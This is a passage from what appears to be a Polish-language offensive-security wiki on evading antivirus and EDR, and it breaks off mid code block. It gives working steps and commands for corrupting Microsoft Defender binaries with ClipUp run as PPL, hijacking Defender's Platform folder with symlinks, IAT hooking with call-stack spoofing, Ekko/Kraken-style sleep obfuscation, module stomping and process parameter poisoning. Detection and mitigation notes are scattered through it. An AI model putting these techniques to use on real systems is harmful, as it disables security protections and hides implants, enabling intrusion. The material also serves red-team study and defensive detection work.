Reguły oparte wyłącznie na podpisie i lista zablokowanych podatnych sterowników firmy Microsoft nie chronią przed nadużyciem zamierzonej funkcjonalności BTR. Warto stosować poniższe korelacje behawioralne, odróżniając przy tym legalne pochodzenie Defendera od dowolnego programu uruchamiającego.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Tworzenie `.sys:changelist` jest nieodłącznym elementem przygotowania BTR. Dodatkowy strumień ADS `.dat` dołączony do tego samego pliku `.sys` jest szczególnie podejrzany, ponieważ Defender w typowej legalnej konfiguracji umieszcza informacje zwrotne poniżej `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 bez zdarzenia System 7045:** skoreluj bezpośrednie utworzenie `HKLM\SYSTEM\CurrentControlSet\Services\<random>` zawierającego `Args=...:changelist` i `Group=Boot Bus Extender` z brakiem odpowiadającego mu zdarzenia instalacji SCM.
- **Sysmon 6 -> 23:** skoreluj załadowanie znanego sterownika BTR spoza łańcucha pochodzenia Defendera z następującym po nim usunięciem pliku przypisanym do `System`/PID 4, zwłaszcza gdy chodzi o pliki binarne związane z bezpieczeństwem.
- **Sysmon 11 -> 23:** zgłaszaj szybkie utworzenie i usunięcie `\SystemRoot\Temp\BootClean.log` przez `System`/PID 4.
- Ograniczaj i audytuj nadawanie/włączanie uprawnienia `SeLoadDriverPrivilege`; sam podpis firmy Microsoft nie wystarcza, by ufać sterownikowi narzędzia zabezpieczającego przygotowanemu przez `cmd.exe`, PowerShell lub nieznany proces.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Nadużywanie funkcji Protected Process Light (PPL) do manipulowania AV/EDR za pomocą LOLBIN-ów

Protected Process Light (PPL) wymusza hierarchię sygnatariuszy i poziomów, dzięki czemu procesy chronione mogą wzajemnie ingerować w siebie tylko wtedy, gdy mają równy lub wyższy poziom ochrony. Z perspektywy ofensywnej, jeśli możesz legalnie uruchomić plik binarny obsługujący PPL i kontrolować jego argumenty, możesz przekształcić nieszkodliwą funkcjonalność (np. rejestrowanie) w ograniczony, mechanizm zapisu oparty na PPL, działający na chronionych katalogach używanych przez AV/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Co sprawia, że proces działa jako PPL
- Docelowy plik EXE (oraz wszystkie załadowane biblioteki DLL) musi być podpisany certyfikatem EKU obsługującym PPL.
- Proces należy utworzyć za pomocą CreateProcess z flagami: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Należy zażądać zgodnego poziomu ochrony, odpowiadającego sygnatariuszowi pliku binarnego (np. `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` dla sygnatariuszy antymalware, `PROTECTION_LEVEL_WINDOWS` dla sygnatariuszy Windows). Nieprawidłowy poziom spowoduje niepowodzenie podczas tworzenia procesu.

Zobacz też szersze wprowadzenie do PP/PPL i ochrony LSASS:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Narzędzia do uruchamiania
- Pomocnik open source: CreateProcessAsPPL (wybiera poziom ochrony i przekazuje argumenty do docelowego pliku EXE):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Schemat użycia:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN: ClipUp.exe
- Podpisany plik binarny systemu `C:\Windows\System32\ClipUp.exe` uruchamia sam siebie i przyjmuje parametr wskazujący ścieżkę, pod którą zapisze plik dziennika.
- Po uruchomieniu jako proces PPL zapis pliku odbywa się z ochroną PPL.
- ClipUp nie potrafi analizować ścieżek zawierających spacje; użyj krótkich ścieżek 8.3, aby wskazać lokalizacje zwykle chronione.

Narzędzia pomocnicze do krótkich ścieżek 8.3
- Wyświetlanie krótkich nazw: `dir /x` w każdym katalogu nadrzędnym.
- Wyznaczanie krótkiej ścieżki w cmd: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Schemat nadużycia (abstrakcyjny)
1) Uruchom obsługujący PPL plik LOLBIN (ClipUp) z opcją `CREATE_PROTECTED_PROCESS`, używając programu uruchamiającego (np. CreateProcessAsPPL).
2) Przekaż argument ścieżki dziennika ClipUp, aby wymusić utworzenie pliku w chronionym katalogu AV (np. Defender Platform). W razie potrzeby użyj krótkich nazw 8.3.
3) Jeśli docelowy plik binarny jest zwykle otwarty/zablokowany przez AV podczas działania (np. MsMpEng.exe), zaplanuj zapis podczas rozruchu, przed uruchomieniem AV, instalując usługę autostartu, która niezawodnie uruchamia się wcześniej. Zweryfikuj kolejność rozruchu za pomocą Process Monitor (rejestrowanie rozruchu).
4) Po ponownym uruchomieniu zapis z ochroną PPL następuje przed zablokowaniem plików binarnych przez AV, uszkadzając plik docelowy i uniemożliwiając uruchomienie.

Przykładowe wywołanie (ścieżki zredagowane/skrócone ze względów bezpieczeństwa):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Uwagi i ograniczenia
- Nie można kontrolować zawartości zapisywanej przez ClipUp, a jedynie jej lokalizację; ta metoda nadaje się do uszkadzania plików, a nie do precyzyjnego wstrzykiwania zawartości.
- Do zainstalowania/uruchomienia usługi i zaplanowania ponownego uruchomienia wymagane są lokalne uprawnienia administratora/SYSTEM.
- Kluczowe znaczenie ma czas: plik docelowy nie może być otwarty; wykonanie podczas rozruchu pozwala uniknąć blokad plików.

Wykrywanie
- Tworzenie procesu `ClipUp.exe` z nietypowymi argumentami, zwłaszcza gdy jego procesem nadrzędnym jest niestandardowy program uruchamiający, w okolicy rozruchu systemu.
- Nowe usługi skonfigurowane do automatycznego uruchamiania podejrzanych plików binarnych i konsekwentnie startujące przed Defenderem/AV. Zbadaj utworzenie/modyfikację usługi poprzedzające niepowodzenia uruchomienia Defendera.
- Monitorowanie integralności plików binarnych Defendera/katalogów Platform; nieoczekiwane utworzenia/modyfikacje plików przez procesy z flagami procesu chronionego.
- Telemetria ETW/EDR: szukaj procesów utworzonych z opcją `CREATE_PROTECTED_PROCESS` oraz nietypowego użycia poziomu PPL przez pliki binarne niezwiązane z AV.

Środki zaradcze
- WDAC/Code Integrity: ogranicz, które podpisane pliki binarne mogą działać jako PPL i w ramach jakich procesów nadrzędnych; blokuj wywoływanie ClipUp poza uzasadnionymi kontekstami.
- Higiena usług: ogranicz tworzenie i modyfikowanie usług uruchamianych automatycznie oraz monitoruj manipulowanie kolejnością ich uruchamiania.
- Upewnij się, że ochrona przed manipulacją w Microsoft Defender i zabezpieczenia wczesnego uruchamiania są włączone; badaj błędy uruchamiania wskazujące na uszkodzenie plików binarnych.
- Rozważ wyłączenie generowania krótkich nazw 8.3 na woluminach, na których znajdują się narzędzia zabezpieczające, jeśli jest to zgodne z Twoim środowiskiem (dokładnie to przetestuj).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Manipulowanie Microsoft Defender przez przejęcie folderu wersji platformy za pomocą dowiązania symbolicznego

Windows Defender wybiera platformę, z której działa, wyliczając podfoldery w lokalizacji:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Wybiera podfolder z najwyższym leksykograficznie ciągiem wersji (np. `4.18.25070.5-0`), a następnie uruchamia z niego procesy usługi Defender (odpowiednio aktualizując ścieżki usługi i wpisy rejestru). Przy wyborze uwzględnia wpisy katalogów, w tym punkty ponownej analizy katalogów (dowiązania symboliczne). Administrator może wykorzystać tę sytuację, aby przekierować Defendera do ścieżki zapisywalnej przez atakującego i doprowadzić do bocznego ładowania biblioteki DLL lub zakłócenia działania usługi.<sup>[[21]](#references)[[22]](#references)</sup>

Warunki wstępne
- Lokalne uprawnienia administratora (niezbędne do utworzenia katalogów/dowiązań symbolicznych w folderze Platform)
- Możliwość ponownego uruchomienia komputera lub wywołania ponownego wyboru platformy Defendera (restart usługi podczas rozruchu)
- Wystarczą wbudowane narzędzia (mklink)

Dlaczego to działa
- Defender blokuje zapis w swoich folderach, ale przy wyborze platformy ufa wpisom katalogów i wybiera wersję o najwyższej pozycji leksykograficznej, nie sprawdzając, czy cel wskazuje chronioną/zaufaną ścieżkę.

Instrukcja krok po kroku (przykład)
1) Przygotuj zapisywalną kopię bieżącego folderu platformy, np. `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Utwórz w folderze Platform dowiązanie symboliczne do katalogu o wyższej wersji, wskazujące na Twój folder:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Wywołaj ponowny wybór (zalecane ponowne uruchomienie komputera):
```cmd
shutdown /r /t 0
```
4) Sprawdź, czy MsMpEng.exe (WinDefend) działa ze ścieżki przekierowanej:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Powinna być widoczna nowa ścieżka procesu w lokalizacji `C:\TMP\AV\`, a konfiguracja usługi i rejestr powinny odzwierciedlać tę lokalizację.

Możliwości po wykorzystaniu luki
- Boczne ładowanie biblioteki DLL/wykonanie kodu: umieść lub podmień biblioteki DLL ładowane przez Defendera z jego katalogu aplikacji, aby wykonać kod w procesach Defendera. Zobacz powyższą sekcję: [Boczne ładowanie bibliotek DLL i proxy](#dll-sideloading--proxying).
- Zatrzymanie/odmowa działania usługi: Usuń dowiązanie symboliczne wersji, aby przy następnym uruchomieniu skonfigurowana ścieżka nie była dostępna, a Defender nie mógł się uruchomić:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Pamiętaj, że ta technika sama w sobie nie zapewnia eskalacji uprawnień; wymaga praw administratora.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Hookowanie API/IAT + fałszowanie stosu wywołań za pomocą PIC (w stylu Crystal Kit)

Zespoły red team mogą przenieść unikanie wykrycia w czasie działania z implantu C2 bezpośrednio do modułu docelowego, hookując jego tablicę adresów importu (IAT) i kierując wybrane API przez kontrolowany przez atakującego kod niezależny od położenia (PIC). Pozwala to uogólnić unikanie wykrycia poza niewielki zestaw API udostępniany przez wiele zestawów narzędzi (np. CreateProcessA) i rozszerza te same zabezpieczenia na BOF-y oraz biblioteki DLL używane po eksploatacji.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Podejście ogólne
- Umieść obiekt PIC obok modułu docelowego za pomocą programu ładującego refleksyjnie (dołączonego na początku lub jako plik towarzyszący). PIC musi być samowystarczalny i niezależny od położenia.
- Podczas ładowania biblioteki DLL hosta przejdź przez IMAGE_IMPORT_DESCRIPTOR i zmodyfikuj wpisy IAT dotyczące wybranych importów (np. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc), aby wskazywały na cienkie opakowania PIC.
- Każde opakowanie PIC wykonuje działania omijające wykrywanie, a następnie przekazuje sterowanie do właściwego adresu API. Typowe działania obejmują:
  - Maskowanie/odmaskowywanie pamięci na czas wywołania (np. szyfrowanie obszarów beaconu, RWX→RX, zmiana nazw/uprawnień stron), a następnie przywrócenie stanu po wywołaniu.
  - Fałszowanie stosu wywołań: utwórz wiarygodnie wyglądający stos i przejdź do docelowego API, aby analiza stosu wywołań wskazywała oczekiwane ramki.<sup>[[9]](#references)</sup>
- Aby zapewnić zgodność, wyeksportuj interfejs umożliwiający skryptowi Aggressor (lub jego odpowiednikowi) rejestrowanie interfejsów API, które mają być hookowane dla Beacon, BOF-ów i bibliotek DLL używanych po eksploatacji.

Dlaczego w tym przypadku hookowanie IAT
- Działa dla każdego kodu korzystającego z hookowanego importu, bez modyfikowania kodu narzędzia ani polegania na Beaconie w celu pośredniczenia w wybranych wywołaniach API.
- Obejmuje biblioteki DLL używane po eksploatacji: hookowanie LoadLibrary* pozwala przechwytywać ładowanie modułów (np. System.Management.Automation.dll, clr.dll) i stosować takie samo maskowanie/unikanie analizy stosu do ich wywołań API.
- Przywraca możliwość niezawodnego używania poleceń uruchamiających procesy po eksploatacji w obliczu detekcji opartych na stosie wywołań, dzięki opakowaniu CreateProcessA/W.

Szkic minimalnego hooka IAT (pseudokod x64 w C/C++)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Uwagi
- Zastosuj poprawkę po relokacjach/ASLR, a przed pierwszym użyciem importu. Refleksyjne programy ładujące, takie jak TitanLdr/AceLdr, pokazują, jak hookować podczas wykonywania DllMain załadowanego modułu.
- Opakowania powinny być małe i bezpieczne dla PIC; właściwe API pobieraj z oryginalnej wartości IAT zapisanej przed poprawką albo za pomocą LdrGetProcedureAddress.
- Stosuj przejścia RW → RX dla PIC i nie pozostawiaj stron jednocześnie zapisywalnych i wykonywalnych.

Procedura pomocnicza do fałszowania stosu wywołań
- Procedury pomocnicze PIC w stylu Draugr budują fałszywy łańcuch wywołań (adresy powrotu wewnątrz wiarygodnie wyglądających modułów), a następnie przekazują sterowanie do właściwego API.
- Pozwala to ominąć detekcje, które oczekują kanonicznych stosów wywołań z Beacon/BOF-ów przy wywołaniach wrażliwych API.
- Połącz z technikami cięcia stosu/łączenia stosu, aby znaleźć się w oczekiwanych ramkach przed prologiem API.

Integracja operacyjna
- Dołącz refleksyjny program ładujący do bibliotek DLL post‑ex, aby PIC i hooki inicjalizowały się automatycznie po załadowaniu biblioteki DLL.
- Użyj skryptu Aggressor do rejestrowania docelowych interfejsów API, aby Beacon i BOF-y mogły korzystać z tej samej ścieżki unikania wykrycia bez zmian w kodzie.

Uwagi dotyczące wykrywania/DFIR
- Integralność IAT: wpisy wskazujące adresy spoza obrazu (sterta/pamięć anonimowa); okresowa weryfikacja wskaźników importu.
- Anomalie stosu: adresy powrotu nienależące do załadowanych obrazów; nagłe przejścia do PIC spoza obrazu; niespójne pochodzenie RtlUserThreadStart.
- Telemetria programu ładującego: zapisy w IAT wewnątrz procesu, wczesna aktywność DllMain modyfikująca thunk-i importu, nieoczekiwane obszary RX tworzone podczas ładowania.
- Unikanie ładowania obrazów: jeśli hookujesz LoadLibrary*, monitoruj podejrzane ładowania zestawów automatyzacji/CLR skorelowane ze zdarzeniami maskowania pamięci.

Powiązane elementy i przykłady
- Refleksyjne programy ładujące, które wykonują poprawianie IAT podczas ładowania (np. TitanLdr, AceLdr)
- Hooki maskowania pamięci (np. simplehook) i PIC z cięciem stosu (stackcutting)
- Procedury pośredniczące PIC do fałszowania stosu wywołań (np. Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Hookowanie IAT w czasie importu + zaciemnianie uśpienia (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hooki IAT w czasie importu za pośrednictwem rezydentnego PICO

Jeśli kontrolujesz refleksyjny program ładujący, możesz hookować importy **podczas** `ProcessImports()`, zastępując wskaźnik `GetProcAddress` programu ładującego własnym resolverem, który najpierw sprawdza hooki:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Utwórz **rezydentny PICO** (trwały obiekt PIC), który przetrwa po zwolnieniu pamięci przez tymczasowy PIC programu ładującego.
- Wyeksportuj funkcję `setup_hooks()`, która nadpisuje resolver importów programu ładującego (np. `funcs.GetProcAddress = _GetProcAddress`).
- W `_GetProcAddress` pomijaj importy według numeru porządkowego i używaj wyszukiwania hooków opartego na hashu, takiego jak `__resolve_hook(ror13hash(name))`. Jeśli hook istnieje, zwróć go; w przeciwnym razie wywołaj rzeczywisty `GetProcAddress`.
- Zarejestruj cele hooków w czasie łączenia za pomocą wpisów Crystal Palace `addhook "MODULE$Func" "hook"`. Hook pozostaje dostępny, ponieważ znajduje się wewnątrz rezydentnego PICO.

Zapewnia to **przekierowanie IAT w czasie importu** bez poprawiania sekcji kodu załadowanej biblioteki DLL po jej załadowaniu.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Wymuszanie importów obsługujących hooki, gdy cel używa przechodzenia po PEB

Hooki w czasie importu uruchamiają się tylko wtedy, gdy dana funkcja rzeczywiście znajduje się w IAT celu. Jeśli moduł rozwiązuje adresy API za pomocą przechodzenia po PEB i hashu (bez wpisu importu), wymuś rzeczywisty import, aby ścieżka `ProcessImports()` programu ładującego mogła go wykryć:

- Zastąp rozwiązywanie eksportów na podstawie hashu (np. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) bezpośrednim odwołaniem, takim jak `&WaitForSingleObject`.
- Kompilator emituje wpis IAT, umożliwiając przechwytywanie, gdy loader refleksyjny rozwiązuje importy.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Obfuskacja uśpienia/bezczynności w stylu Ekko bez modyfikowania `Sleep()`

Zamiast modyfikować `Sleep`, przechwytuj **rzeczywiste prymitywy oczekiwania/IPC** używane przez implant (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). W przypadku długiego oczekiwania opakuj wywołanie w łańcuch obfuskacji w stylu Ekko, który szyfruje obraz w pamięci na czas bezczynności:<sup>[[31]](#references)[[27]](#references)</sup>

- Użyj `CreateTimerQueueTimer`, aby zaplanować sekwencję wywołań zwrotnych wywołujących `NtContinue` z odpowiednio spreparowanymi ramkami `CONTEXT`.
- Typowy łańcuch (x64): ustaw obraz jako `PAGE_READWRITE` → zaszyfruj RC4 za pomocą `advapi32!SystemFunction032` cały zamapowany obraz → wykonaj blokujące oczekiwanie → odszyfruj RC4 → **przywróć uprawnienia poszczególnych sekcji** , przechodząc przez sekcje PE → zasygnalizuj zakończenie.
- `RtlCaptureContext` dostarcza szablon `CONTEXT`; sklonuj go do wielu ramek i ustaw rejestry (`Rip/Rcx/Rdx/R8/R9`), aby wywołać każdy etap.

Szczegół operacyjny: zwracaj „powodzenie” w przypadku długiego oczekiwania (np. `WAIT_OBJECT_0`), aby wywołujący kontynuował działanie, gdy obraz jest zamaskowany. Ten wzorzec ukrywa moduł przed skanerami w okresach bezczynności i pozwala uniknąć klasycznego sygnaturowego „zmodyfikowanego `Sleep()`”.

Pomysły na wykrywanie (na podstawie telemetrii)
- Serie wywołań zwrotnych `CreateTimerQueueTimer` wskazujących na `NtContinue`.
- Użycie `advapi32!SystemFunction032` na dużych, ciągłych buforach o rozmiarze obrazu.
- `VirtualProtect` obejmujące duży zakres, po którym następuje niestandardowe przywrócenie uprawnień poszczególnych sekcji.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Rejestracja CFG w czasie wykonywania dla gadżetów obfuskacji uśpienia

Na celach z włączonym CFG pierwszy skok pośredni do gadżetu w środku funkcji, takiego jak `jmp [rbx]` lub `jmp rdi`, zwykle powoduje awarię procesu z kodem `STATUS_STACK_BUFFER_OVERRUN`, ponieważ gadżetu nie ma w metadanych CFG modułu. Aby łańcuchy w stylu Ekko/Kraken działały w zahartowanych procesach:<sup>[[30]](#references)</sup>

- Zarejestruj każde pośrednie miejsce docelowe używane przez łańcuch za pomocą `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` oraz wpisów `CFG_CALL_TARGET_VALID`.
- W przypadku adresów wewnątrz załadowanych obrazów (`ntdll`, `kernel32`, `advapi32`) zakres `MEMORY_RANGE_ENTRY` musi zaczynać się od **bazy obrazu** i obejmować **pełny rozmiar obrazu**.
- W przypadku regionów mapowanych ręcznie/PIC/nadpisanych użyj zamiast tego **bazy alokacji** i jej rozmiaru.
- Oznacz nie tylko gadżet dyspozytora, lecz także eksporty osiągane pośrednio (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, wywołania systemowe oczekiwania/zdarzeń) oraz wszelkie kontrolowane przez atakującego sekcje wykonywalne, które staną się pośrednimi celami.

Dzięki temu łańcuchy uśpienia w stylu ROP/JOP zmieniają się z „działających tylko w procesach bez CFG” w wielokrotnego użytku prymityw dla `explorer.exe`, przeglądarek, `svchost.exe` i innych punktów końcowych skompilowanych z opcją `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Bezpieczne dla CET fałszowanie stosu uśpionych wątków

Pełna podmiana `CONTEXT` jest łatwa do wykrycia i może powodować problemy w systemach z CET Shadow Stack, ponieważ spreparowane `Rip` musi nadal zgadzać się ze sprzętowym stosem cieni. Bezpieczniejszy wzorzec maskowania uśpienia to:<sup>[[30]](#references)</sup>

- Wybierz inny wątek w tym samym procesie i odczytaj granice stosu jego `NT_TIB` / TEB (`StackBase`, `StackLimit`) za pomocą `NtQueryInformationThread`.
- Wykonaj kopię zapasową rzeczywistego TEB/TIB bieżącego wątku.
- Uchwyć rzeczywisty kontekst wątku podczas uśpienia za pomocą `GetThreadContext`.
- Kopiuj **tylko** rzeczywisty `Rip` do fałszywego kontekstu, pozostawiając sfabrykowany stan `Rsp`/stosu bez zmian.
- Podczas uśpienia skopiuj `NT_TIB` fałszywego wątku do bieżącego TEB, aby mechanizmy śledzące stos rozwijały go w prawidłowym zakresie stosu.
- Po zakończeniu oczekiwania przywróć oryginalny TIB i kontekst wątku.

Pozwala to zachować zgodny z CET wskaźnik instrukcji, jednocześnie wprowadzając w błąd mechanizmy śledzące stos EDR, które ufają metadanym stosu TEB podczas weryfikacji rozwijania stosu.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Alternatywa oparta na APC: Kraken Mask

Jeśli dyspozycja z kolejki timerów jest zbyt charakterystyczna, tę samą sekwencję uśpienia, szyfrowania, fałszowania i przywracania można wykonać z użyciem wstrzymanego wątku pomocniczego i kolejkowanych APC:<sup>[[27]](#references)</sup>

- Utwórz wątek pomocniczy z `NtTestAlert` jako punktem wejścia.
- Zakolejkuj przygotowane ramki `CONTEXT`/APC za pomocą `NtQueueApcThread` i obsłuż je za pomocą `NtAlertResumeThread`.
- Przechowuj stan łańcucha na stercie, a nie na stosie wątku pomocniczego, aby uniknąć wyczerpania domyślnego stosu wątku o rozmiarze 64 KB.
- Użyj `NtSignalAndWaitForSingleObject`, aby atomowo zasygnalizować zdarzenie startowe i zablokować wątek.
- Wstrzymaj główny wątek przed przywróceniem TIB/kontekstu (`NtSuspendThread` → przywrócenie → `NtResumeThread`), aby skrócić okno wyścigu, w którym skaner mógłby przechwycić częściowo przywrócony stos.

Zastępuje to sygnaturę `CreateTimerQueueTimer` + `NtContinue` sygnaturą wątku pomocniczego/APC, zachowując te same cele maskowania RC4 i fałszowania stosu.

Dodatkowe pomysły na wykrywanie
- `NtSetInformationVirtualMemory` z `VmCfgCallTargetInformation` tuż przed uśpieniem, oczekiwaniem lub dyspozycją APC.
- `GetThreadContext`/`SetThreadContext` stosowane wokół `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` lub `ConnectNamedPipe`.
- `NtQueryInformationThread`, po którym następują bezpośrednie zapisy do granic stosu TEB/TIB bieżącego wątku.
- Łańcuchy `NtQueueApcThread`/`NtAlertResumeThread`, które pośrednio wywołują `SystemFunction032`, `VirtualProtect` lub funkcje pomocnicze przywracające uprawnienia sekcji.
- Wielokrotne użycie krótkich sygnatur gadżetów, takich jak `FF 23` (`jmp [rbx]`) lub `FF E7` (`jmp rdi`), jako punktów przestawienia dyspozycji wewnątrz podpisanych modułów.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Precyzyjne podmienianie modułów

Podmienianie modułów uruchamia ładunki z sekcji **`.text` biblioteki DLL już zmapowanej w procesie docelowym** , zamiast przydzielać oczywistą prywatną pamięć wykonywalną lub ładować nową, jednorazową bibliotekę DLL. Celem nadpisania powinien być **załadowany obraz oparty na pliku dyskowym** , którego obszar kodu pomieści ładunek bez uszkadzania ścieżek kodu, których proces nadal potrzebuje.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Niezawodny wybór celu

Naiwne podmienianie typowych modułów, takich jak `uxtheme.dll` lub `comctl32.dll`, jest zawodne: biblioteka DLL może nie być załadowana w procesie zdalnym, a zbyt mały obszar kodu spowoduje awarię procesu. Bardziej niezawodny sposób postępowania to:

1. Wylicz moduły procesu docelowego i utwórz **listę dołączanych bibliotek zawierającą wyłącznie nazwy** już załadowanych bibliotek DLL.
2. Najpierw zbuduj ładunek i zapisz jego **dokładny rozmiar w bajtach**.
3. Przeskanuj biblioteki DLL na dysku i porównaj **`.text` `Misc_VirtualSize`** sekcji PE z rozmiarem ładunku. Ma to większe znaczenie niż rozmiar pliku, ponieważ odzwierciedla rozmiar sekcji wykonywalnej **po załadowaniu do pamięci**.
4. Przeanalizuj **tablicę adresów eksportów (EAT)** i wybierz RVA eksportowanej funkcji jako początkowy offset nadpisywania.
5. Oblicz **zasięg oddziaływania**: jeśli ładunek przekracza granicę wybranej funkcji, nadpisze sąsiednie eksporty umieszczone za nią w pamięci.

Typowe narzędzia rozpoznawcze i selekcyjne spotykane w praktyce:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Uwagi operacyjne
- Preferuj biblioteki DLL **już załadowane** do procesu zdalnego, aby uniknąć telemetrii związanej z `LoadLibrary`/nieoczekiwanym załadowaniem obrazu.
- Preferuj eksporty, które są rzadko wykonywane przez aplikację docelową; w przeciwnym razie zwykłe ścieżki kodu mogą trafić na nadpisane bajty przed utworzeniem wątku lub po nim.
- W przypadku dużych implantów często trzeba zmienić sposób osadzania kodu powłoki: zamiast literału tekstowego użyć **tablicy bajtów/inicjalizatora w nawiasach klamrowych** , aby cały bufor był prawidłowo reprezentowany w kodzie wstrzykiwacza.

Pomysły na wykrywanie
- Zapis zdalny do **wykonywalnych stron opartych na obrazie** (`MEM_IMAGE`, `PAGE_EXECUTE*`) zamiast częściej spotykanych prywatnych alokacji RWX/RX.
- Punkty wejścia eksportów, których bajty w pamięci nie są już zgodne z odpowiadającym im plikiem na dysku.
- Wątki zdalne lub zmiany kontekstu przekazujące wykonanie, które rozpoczynają się wewnątrz eksportu legalnej biblioteki DLL, którego pierwsze bajty zostały niedawno zmodyfikowane.
- Podejrzane sekwencje `VirtualProtect(Ex)` / `WriteProcessMemory` dotyczące stron `.text` bibliotek DLL, po których następuje tworzenie wątku.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Zatruwanie parametrów procesu (P3)

Zatruwanie parametrów procesu (P3) to technika **wstrzykiwania do procesu / omijania EDR** , która pozwala uniknąć klasycznej ścieżki zdalnego zapisu (`VirtualAllocEx` + `WriteProcessMemory`). Zamiast kopiować bajty do już działającego procesu docelowego, wykorzystuje fakt, że system Windows **kopiuje wybrane parametry startowe `CreateProcessW` do procesu potomnego** i przechowuje je wewnątrz `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Nośniki podatne na zatrucie, kopiowane przez `CreateProcessW`

Przydatne nośniki to:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (z `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Ograniczenia praktyczne dotyczące nośników:

- `lpCommandLine` musi wskazywać na **pamięć z możliwością zapisu** dla `CreateProcessW`, a jego długość jest ograniczona do **32 767 znaków Unicode** , łącznie z terminującym znakiem null.
- `lpEnvironment` musi wskazywać na blok środowiska Unicode złożony z kolejnych ciągów `NAME=VALUE\0`, zakończonych dodatkowym `\0`.
- `lpReserved` jest oficjalnie zarezerwowane, dlatego mapowanie `ShellInfo` należy traktować jako szczegół implementacyjny, a nie stabilny, udokumentowany kontrakt.

Dzięki temu zwykłe tworzenie procesu staje się **mechanizmem transferu ładunku**. Operator tworzy proces potomny z danymi startowymi kontrolowanymi przez atakującego i pozwala systemowi Windows wykonać kopiowanie między procesami.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Zdalne wyszukiwanie bez zdalnych interfejsów API zapisu

Po utworzeniu procesu potomnego zlokalizuj skopiowany bufor za pomocą mechanizmów **tylko do odczytu** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → pobierz `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Odczytaj zdalny `PEB`
3. Przejdź do `PEB.ProcessParameters`
4. Odczytaj `RTL_USER_PROCESS_PARAMETERS`
5. Użyj wybranego wskaźnika:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Minimalny przebieg:

```c
